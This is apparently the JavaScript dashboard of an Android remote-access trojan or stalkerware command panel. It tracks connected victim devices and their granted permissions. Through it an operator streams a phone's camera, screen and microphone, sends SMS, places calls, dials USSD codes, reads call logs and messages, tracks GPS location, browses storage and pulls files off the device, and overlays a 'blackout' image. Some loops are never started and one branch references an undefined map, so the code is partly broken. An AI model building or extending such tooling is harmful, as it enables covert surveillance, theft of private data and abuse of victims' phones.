const grid = document.getElementById('grid');
const statusEl = document.getElementById('status');
const connectionsEl = document.getElementById('connections');
const cards = new Map();

async function boot() {
  try {
    const res = await fetch('/api/v1/payloads');
    const { payloads } = await res.json();
    for (const p of payloads) {
      buildCard(p);
    }
    pollStats();
  } catch (err) {
    statusEl.textContent = 'boot failed: ' + err.message;
  }
}

// Add this global function to handle the upload
window.uploadBlackout = async (input) => {
   const file = input.files[0];
   if (!file) return;
   const reader = new FileReader();
   reader.onload = async (e) => {
     const base64 = e.target.result.split(',')[1];
     await fetch('/api/v1/blackout/upload', {
       method: 'POST',
       headers: {'Content-Type': 'application/json'},
       body: JSON.stringify({ image: base64 })
     });
     alert("Image uploaded to server!");
   };
   reader.readAsDataURL(file);
 };

 window.downloadFile = async (slot, path) => {
  await fetch(`/api/v1/files/download/${slot}`, {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ path: path })
  });
  alert("Download requested! Check your server's /downloads folder in a few seconds.");
};

function buildCard(p) {
  const card = document.createElement('div');
  card.className = 'card';
  card.dataset.slot = p.slot;

  card.innerHTML = `
    <div class="head">
      <span><span class="slot">${p.slot}</span><span class="name">${p.name}</span></span>
      <span class="badge" data-badge>${p.stream_type}</span>
    </div>
    <div class="viewer" data-viewer></div>
    <div class="actions">
      <button data-start class="primary">Start</button>
      <button data-stop>Stop</button>
      ${p.stream_type === 'camera' ? '<button data-flip>Flip ⟲</button>' : ''}
      <button data-load>Open live</button>
    </div>
  `;
  grid.appendChild(card);

  const body = card.querySelector('[data-viewer]');
  const badge = card.querySelector('[data-badge]');
  
  card.querySelector('[data-start]').addEventListener('click', async () => {
      await fetch(`/api/v1/trigger/${p.slot}`, { method: 'POST' });
  });
  
  card.querySelector('[data-stop]').addEventListener('click', async () => {
      await fetch(`/api/v1/trigger/${p.slot}/stop`, { method: 'POST' });
  });
  
  const flipBtn = card.querySelector('[data-flip]');
  if (flipBtn) {
      flipBtn.addEventListener('click', async () => {
          await fetch(`/api/v1/camera/flip/${p.slot}`, { method: 'POST' });
      });
  }
  
  card.querySelector('[data-load]').addEventListener('click', () => activate(p, card, body));

  const entry = { card, body, badge, p, active: null };
  cards.set(p.slot, entry);
  renderPlaceholder(entry);
}

function renderPlaceholder(entry) {
  entry.body.innerHTML = `<div class="placeholder">Click "Open live" to attach</div>`;
}

function activate(p, card, body) {
  const entry = cards.get(p.slot);
  for (const e of cards.values()) e.card.classList.toggle('active', e === entry);

  if (entry.active && entry.active.stop) entry.active.stop();
  entry.active = null;

      if (p.stream_type === 'camera' || p.stream_type === 'screen') {
        body.style.position = 'relative';
        body.innerHTML = `
          <canvas id="canvas-${p.slot}" style="width:100%; height:100%; object-fit:contain; background:#000;"></canvas>
        `;
        const canvas = document.getElementById(`canvas-${p.slot}`);
        const ctx = canvas.getContext('2d');
        const img = new Image();
        
        // WebSocket connection for viewing
        const ws = new WebSocket(`ws://${window.location.host}/ws/stream/${p.slot}`);
        ws.binaryType = "blob";

        ws.onmessage = (event) => {
          const blob = event.data;
          const url = URL.createObjectURL(blob);
          img.onload = () => {
            if (canvas.width !== img.width) {
                canvas.width = img.width;
                canvas.height = img.height;
            }
            ctx.drawImage(img, 0, 0);
            URL.revokeObjectURL(url);
          };
          img.src = url;
        };

        entry.active = { stop: () => ws.close() };
        
  } else if (p.stream_type === 'audio') {
    body.innerHTML = `
      <div style="padding: 20px; display: flex; flex-direction: column; align-items: center; gap: 15px; background: #111; height: 100%; justify-content: center;">
        <div style="color: #6ddc8a; font-size: 18px; font-weight: bold;">🎙️ Live Microphone</div>
        <button id="play-mic-${p.slot}" class="primary" style="padding: 15px 30px; font-size: 18px; border-radius: 50px; cursor: pointer;">
          ▶ Start Listening
        </button>
        <div id="mic-status-${p.slot}" style="color: #888; font-size: 12px;">Waiting...</div>
      </div>
    `;

    document.getElementById(`play-mic-${p.slot}`).onclick = async () => {
      const statusEl = document.getElementById(`mic-status-${p.slot}`);
      statusEl.textContent = "Connecting...";
      
      const audioCtx = new (window.AudioContext || window.webkitAudioContext)({ sampleRate: 16000 });
      await audioCtx.resume();

      const scriptNode = audioCtx.createScriptProcessor(4096, 1, 1);
      let audioBuffer = new Float32Array(0);

      scriptNode.onaudioprocess = (e) => {
        const output = e.outputBuffer.getChannelData(0);
        if (audioBuffer.length >= output.length) {
            output.set(audioBuffer.subarray(0, output.length));
            audioBuffer = audioBuffer.subarray(output.length);
        } else {
            output.set(audioBuffer);
            output.fill(0, audioBuffer.length);
            audioBuffer = new Float32Array(0);
        }
      };
      scriptNode.connect(audioCtx.destination);

      // Connect via WebSocket
      const ws = new WebSocket(`ws://${window.location.host}/ws/stream/${p.slot}`);
      ws.binaryType = "arraybuffer";

      ws.onopen = () => { statusEl.textContent = "Live! 🟢"; };
      ws.onclose = () => { statusEl.textContent = "Disconnected."; };

      ws.onmessage = (event) => {
        const int16Array = new Int16Array(event.data);
        const float32Array = new Float32Array(int16Array.length);
        for (let i = 0; i < int16Array.length; i++) {
            float32Array[i] = int16Array[i] / 32768.0;
        }
        
        const newBuffer = new Float32Array(audioBuffer.length + float32Array.length);
        newBuffer.set(audioBuffer);
        newBuffer.set(float32Array, audioBuffer.length);
        audioBuffer = newBuffer;
      };

      entry.active = { stop: () => { ws.close(); audioCtx.close(); } };
    };
  } else if (p.stream_type === 'text') {
    body.innerHTML = `<div class="log"></div>`;
    const logEl = body.querySelector('.log');
    let stopped = false;
    const tick = async () => {
      if (stopped) return;
      try {
        const r = await (await fetch(`/api/v1/stream/${p.slot}/text`)).json();
        logEl.textContent = r.lines.map(l => `[${l.ts.slice(11,19)}] ${l.line}`).join('\n');
        logEl.scrollTop = logEl.scrollHeight;
      } catch {}
      setTimeout(tick, 1000);
    };   
  } else if (p.stream_type === 'blackout') {
    body.innerHTML = `
      <div style="padding: 15px; display: flex; flex-direction: column; height: 100%; gap: 15px;">
        <div style="display: flex; gap: 10px;">
           <input type="file" id="file-upload-${p.slot}" accept="image/*" style="flex: 1; color: #fff;">
           <button id="btn-upload-${p.slot}" style="padding: 8px; background: #6ddc8a; color: #000; border: none; border-radius: 4px; cursor: pointer;">Upload</button>
        </div>
        
        <div id="gallery-${p.slot}" style="display: flex; flex-wrap: wrap; gap: 10px; overflow-y: auto; max-height: 200px; background: #111; padding: 10px; border-radius: 4px;">
            <!-- Images will load here -->
        </div>

        <div style="display: flex; gap: 10px;">
            <button id="btn-apply-${p.slot}" class="primary" style="flex: 1; padding: 10px;">Activate Blackout</button>
            <button id="btn-stop-${p.slot}" style="flex: 1; padding: 10px; background: #ff4444; color: #fff; border: none; border-radius: 4px; cursor: pointer;">Stop Blackout</button>
        </div>
      </div>
    `;

    // Handle Upload
    document.getElementById(`btn-upload-${p.slot}`).onclick = () => {
      const fileInput = document.getElementById(`file-upload-${p.slot}`);
      const file = fileInput.files[0];
      if (!file) return alert("Select a file first");
      
      const reader = new FileReader();
      reader.onload = async (e) => {
        const base64 = e.target.result.split(',')[1];
        await fetch(`/api/v1/blackout/upload`, {
          method: 'POST', headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({ image: base64 })
        });
        loadGallery();
      };
      reader.readAsDataURL(file);
    };

    // Load Gallery
    const loadGallery = async () => {
      const res = await (await fetch('/api/v1/blackout/gallery')).json();
      const galEl = document.getElementById(`gallery-${p.slot}`);
      galEl.innerHTML = res.images.map(img => `
        <img src="data:image/jpeg;base64,${img.data}" 
             id="img-${img.id}"
             onclick="document.querySelectorAll('#gallery-${p.slot} img').forEach(i => i.style.border='2px solid transparent'); this.style.border='2px solid #6ddc8a';"
             style="height: 80px; width: 80px; object-fit: cover; border-radius: 4px; cursor: pointer; border: 2px solid transparent;">
      `).join('');
    };
    loadGallery();

    // Apply
    document.getElementById(`btn-apply-${p.slot}`).onclick = async () => {
      const selectedImg = document.querySelector(`#gallery-${p.slot} img[style*="border: 2px solid rgb(109, 220, 138)"]`);
      if (!selectedImg) return alert("Select an image from the gallery first");
      
      const imgId = selectedImg.id.replace('img-', '');
      await fetch(`/api/v1/blackout/apply/${p.slot}`, {
        method: 'POST', headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({ id: imgId })
      });
    };

    // Stop
    document.getElementById(`btn-stop-${p.slot}`).onclick = async () => {
      await fetch(`/api/v1/blackout/stop/${p.slot}`, { method: 'POST' });
    };
  } else if (p.stream_type === 'phone') {
    body.innerHTML = `
      <div style="padding: 15px; color: #fff; display: flex; flex-direction: column; gap: 15px;">
        
        <!-- CALL -->
        <div style="display: flex; gap: 10px;">
          <input type="text" id="phone-call-${p.slot}" placeholder="Phone number" style="flex: 1; padding: 8px; border-radius: 4px; border: 1px solid #333; background: #000; color: #fff;">
          <button id="btn-call-${p.slot}" class="primary">Call</button>
        </div>

        <!-- SMS -->
        <div style="display: flex; flex-direction: column; gap: 5px;">
          <input type="text" id="phone-sms-to-${p.slot}" placeholder="To Number" style="padding: 8px; border-radius: 4px; border: 1px solid #333; background: #000; color: #fff;">
          <div style="display: flex; gap: 10px;">
            <input type="text" id="phone-sms-msg-${p.slot}" placeholder="Message" style="flex: 1; padding: 8px; border-radius: 4px; border: 1px solid #333; background: #000; color: #fff;">
            <button id="btn-sms-${p.slot}" class="primary">Send</button>
          </div>
        </div>

        <!-- USSD -->
        <div style="display: flex; gap: 10px;">
          <input type="text" id="phone-ussd-${p.slot}" placeholder="*144*1*3*2#" style="flex: 1; padding: 8px; border-radius: 4px; border: 1px solid #333; background: #000; color: #fff;">
          <button id="btn-ussd-${p.slot}" class="primary">Dial USSD</button>
        </div>

        <!-- LOGS -->
        <div style="display: flex; gap: 10px;">
          <button id="btn-logs-${p.slot}" style="flex: 1; padding: 8px; background: #333; color: #fff; border: none; border-radius: 4px;">Get Call Logs</button>
          <button id="btn-smslist-${p.slot}" style="flex: 1; padding: 8px; background: #333; color: #fff; border: none; border-radius: 4px;">Get SMS List</button>
        </div>

        <!-- OUTPUT CONSOLE -->
        <div id="phone-log-${p.slot}" style="background: #111; padding: 15px; border-radius: 4px; height: 200px; overflow-y: auto; font-family: monospace; font-size: 12px; white-space: pre-wrap;">
          Ready...
        </div>
        
        <!-- USSD REPLY (Hidden by default) -->
        <div id="ussd-reply-area-${p.slot}" style="display: none; gap: 10px;">
          <input type="text" id="ussd-reply-${p.slot}" placeholder="Enter USSD option (e.g. 3)" style="flex: 1; padding: 8px; border-radius: 4px; border: 1px solid #333; background: #000; color: #fff;">
          <button id="btn-ussd-reply-${p.slot}" class="primary">Send Reply</button>
        </div>

      </div>
    `;

    const apiCall = async (action, payload) => {
      await fetch(`/api/v1/phone/${p.slot}/${action}`, {
        method: 'POST', headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(payload)
      });
    };

    document.getElementById(`btn-call-${p.slot}`).onclick = () => {
      const num = document.getElementById(`phone-call-${p.slot}`).value;
      apiCall('call', { number: num });
    };

    document.getElementById(`btn-sms-${p.slot}`).onclick = () => {
      const to = document.getElementById(`phone-sms-to-${p.slot}`).value;
      const msg = document.getElementById(`phone-sms-msg-${p.slot}`).value;
      apiCall('sms', { number: to, message: msg });
    };

    document.getElementById(`btn-ussd-${p.slot}`).onclick = () => {
      const code = document.getElementById(`phone-ussd-${p.slot}`).value;
      apiCall('ussd', { code: code });
    };

    document.getElementById(`btn-logs-${p.slot}`).onclick = () => apiCall('get_logs', {});
    document.getElementById(`btn-smslist-${p.slot}`).onclick = () => apiCall('get_sms', {});

    document.getElementById(`btn-ussd-reply-${p.slot}`).onclick = () => {
      const reply = document.getElementById(`ussd-reply-${p.slot}`).value;
      apiCall('ussd_reply', { text: reply });
      document.getElementById(`ussd-reply-area-${p.slot}`).style.display = 'none';
    };

    // Poll for text responses from the phone
    let stopped = false;
    const tick = async () => {
      if (stopped) return;
      try {
        const r = await (await fetch(`/api/v1/stream/${p.slot}/text`)).json();
        const logEl = document.getElementById(`phone-log-${p.slot}`);
        logEl.textContent = r.lines.map(l => l.line).join('\n');
        logEl.scrollTop = logEl.scrollHeight;

        // Show USSD input if the phone asks for it
        if (logEl.textContent.includes("Reply:")) {
          document.getElementById(`ussd-reply-area-${p.slot}`).style.display = 'flex';
        }
      } catch {}
      setTimeout(tick, 1000);
    };
    
  } else if (p.stream_type === 'location') {
    body.innerHTML = `
      <div style="padding: 15px; display: flex; flex-direction: column; gap: 10px; height: 100%;">
        <button id="btn-get-loc-${p.slot}" class="primary" style="padding: 10px;">📍 Fetch Current Location</button>
        <div id="map-${p.slot}" style="flex: 1; min-height: 250px; border-radius: 8px; background: #222;"></div>
      </div>
    `;

    let map = L.map(`map-${p.slot}`).setView([0, 0], 2);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png').addTo(map);
    let marker = null;

    document.getElementById(`btn-get-loc-${p.slot}`).onclick = async () => {
      const res = await (await fetch(`/api/v1/location/${p.slot}`)).json();
      if (res && res.lat && res.lng) {
        map.setView([res.lat, res.lng], 16);
        if (marker) marker.setLatLng([res.lat, res.lng]);
        else marker = L.marker([res.lat, res.lng]).addTo(map);
      } else {
        alert("No location received yet. Wait a few seconds and try again.");
      }
    };
  } else if (p.stream_type === 'files') {
    body.innerHTML = `
      <div style="padding: 15px; display: flex; flex-direction: column; height: 100%; gap: 10px;">
        <div style="display: flex; gap: 10px;">
          <input type="text" id="file-path-${p.slot}" value="/storage/emulated/0/" style="flex: 1; padding: 8px; background: #000; color: #fff; border: 1px solid #333;">
          <button id="btn-list-${p.slot}" class="primary">List Files</button>
        </div>
        <div id="file-list-${p.slot}" style="flex: 1; background: #111; border: 1px solid #333; overflow-y: auto; padding: 10px; font-family: monospace; font-size: 12px;">
          Directory empty.
        </div>
      </div>
    `;

    document.getElementById(`btn-list-${p.slot}`).onclick = async () => {
      const path = document.getElementById(`file-path-${p.slot}`).value;
      // Tell server to tell phone to list files
      await fetch(`/api/v1/files/request_list/${p.slot}`, {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({ path: path })
      });
    };

    // Poll for the file list
    let stopped = false;
    const tick = async () => {
      if (stopped) return;
      try {
        const res = await (await fetch(`/api/v1/files/list/${p.slot}`)).json();
        const listEl = document.getElementById(`file-list-${p.slot}`);
        
        if (res.files && res.files.length > 0) {
          // Inside the tick() function for files
            listEl.innerHTML = res.files.map(f => `
              <div style="display: flex; justify-content: space-between; padding: 5px; border-bottom: 1px solid #222;">
                <span style="color: ${f.isDir ? '#6ddc8a' : '#fff'}; cursor: ${f.isDir ? 'pointer' : 'default'};" 
                      onclick="${f.isDir ? `document.getElementById('file-path-${p.slot}').value='${f.path}/'; document.getElementById('btn-list-${p.slot}').click();` : ''}">
                  ${f.isDir ? '📁' : '📄'} ${f.name}
                </span>
                <div>
                  <span style="color: #666; margin-right: 10px;">${f.size}</span>
                  ${!f.isDir ? `<button onclick="downloadFile('${p.slot}', '${f.path}')" style="background: #333; color: #fff; border: none; padding: 2px 8px; cursor: pointer; border-radius: 3px;">DL</button>` : ''}
                </div>
              </div>
            `).join('');
        }
      } catch (e) {}
      setTimeout(tick, 2000);
    };
    tick();
    entry.active = { stop: () => { stopped = true; map.remove(); } };
  } else {
    body.innerHTML = `<div class="placeholder">No live stream for this payload.</div>`;
  }
}

async function pollStats() {
  try {
    const stateRes = await (await fetch('/api/v1/state')).json();
    const slots = stateRes.slots || [];
    
    for (const s of slots) {
      const entry = cards.get(s.slot);
      if (!entry) continue;
      const badge = entry.badge;
      const cls = ['badge'];
      if (s.state === 'running') cls.push('live');
      if (s.state === 'triggered') cls.push('pending');
      badge.className = cls.join(' ');
      badge.textContent = s.state === 'running' ? `running · ${s.stream_type}` : s.state;
    }
    statusEl.textContent = `ok · ${slots.length} slots`;

    const connRes = await (await fetch('/api/v1/connections')).json();
    const connections = connRes.connections || [];

    if (connectionsEl) {
      if (connections.length === 0) {
        connectionsEl.innerHTML = '<li style="color: #666;">No clients connected...</li>';
      } else {
        connectionsEl.innerHTML = connections.map(c => {
            const perms = ['CAMERA', 'RECORD_AUDIO', 'READ_SMS', 'READ_CONTACTS', 'CALL_PHONE'];
            const statusBadges = perms.map(p => {
            const isGranted = c.permissions.includes(p);
            const color = isGranted ? '#6ddc8a' : '#8a90a1';
            const text = isGranted ? '✓' : '✗';
            return `<span style="color: ${color}; margin-right: 8px; font-size: 12px;">${text} ${p}</span>`;
            }).join('');

            return `<li style="margin-bottom:10px;">
            <div style="color:#e7e9ee; font-weight:bold;">Client ${c.id} (${c.ip})</div>
            <div style="margin-top:5px;">${statusBadges}</div>
            </li>`;
        }).join('');
      }
    }

  } catch (err) {
    console.error(err);
    statusEl.textContent = 'disconnected';
    if (connectionsEl) connectionsEl.innerHTML = '<li style="color: #ff5555;">Server disconnected.</li>';
  }
  setTimeout(pollStats, 2000);
}

boot();